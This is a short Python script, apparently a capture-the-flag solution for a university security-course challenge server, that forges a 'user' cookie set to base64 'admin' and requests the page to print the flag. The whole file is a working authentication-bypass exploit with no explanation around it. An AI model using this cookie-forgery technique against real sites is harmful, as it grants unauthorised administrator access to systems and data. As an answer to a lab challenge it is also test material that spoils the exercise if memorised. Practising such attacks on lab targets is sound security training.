import requests

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25056
link = f"{SERVER}:{PORT}"
DOMAIN = "mustard.stt.rnl.tecnico.ulisboa.pt"

s = requests.Session()

cookie = requests.cookies.RequestsCookieJar()
cookie.set('user', 'YWRtaW4=', domain=DOMAIN)
resp = s.get(link, cookies=cookie)
print("FLAG:", resp.text)

